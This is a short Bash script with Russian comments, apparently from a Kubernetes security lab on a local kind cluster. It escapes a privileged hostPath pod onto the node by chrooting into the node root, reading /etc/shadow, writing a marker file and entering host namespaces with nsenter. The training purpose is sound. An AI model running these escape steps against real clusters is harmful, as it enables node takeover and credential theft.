#!/usr/bin/env bash
# Атака 01: побег на ноду из privileged-пода с hostPath.
# "Хост" здесь это нода kind (docker-контейнер), ваш компьютер не затрагивается.
set -uo pipefail
NS=lab; POD=debug-tools
run() { echo "+ $*"; "$@"; }

echo "== 1. Кто мы и где: хостовые процессы видны из-за hostPID"
run kubectl -n $NS exec $POD -- sh -c 'hostname; ps | head -5'

echo "== 2. Входим в корень ноды через chroot на смонтированный hostPath"
run kubectl -n $NS exec $POD -- chroot /host sh -c 'hostname; cat /etc/shadow | head -3'

echo "== 3. Пишем файл прямо в файловую систему ноды"
run kubectl -n $NS exec $POD -- sh -c 'echo "owned by lab-01" > /host/tmp/lab01-pwned'

echo "== 4. Уходим в пространства имён PID 1 хоста (nsenter)"
OUT4="$(run kubectl -n $NS exec $POD -- nsenter -t 1 -m -u -i -n -p -- sh -c 'hostname; ls /tmp/lab01-pwned' 2>&1)"
echo "$OUT4"
if echo "$OUT4" | grep -q '^/tmp/lab01-pwned$'; then echo "ATTACK-RESULT: success"; else echo "ATTACK-RESULT: failed"; fi
